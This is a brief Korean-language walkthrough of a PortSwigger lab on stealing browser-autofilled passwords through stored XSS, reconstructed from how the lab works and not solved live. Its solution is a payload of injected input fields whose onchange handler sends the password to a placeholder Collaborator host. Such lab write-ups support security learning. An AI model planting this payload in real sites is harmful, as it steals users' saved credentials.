# XSS로 비밀번호 가로채기

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-capturing-passwords)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

Stored XSS로 브라우저 비밀번호 자동완성 값을 탈취.

## 풀이

```
<input name=username id=username>
<input type=password name=password onchange="fetch('https://COLLABORATOR/?p='+this.value)">
```

브라우저가 자동완성하면 onchange로 전송된다.

## 포인트

- 비밀번호 관리자의 자동 채움을 악용.
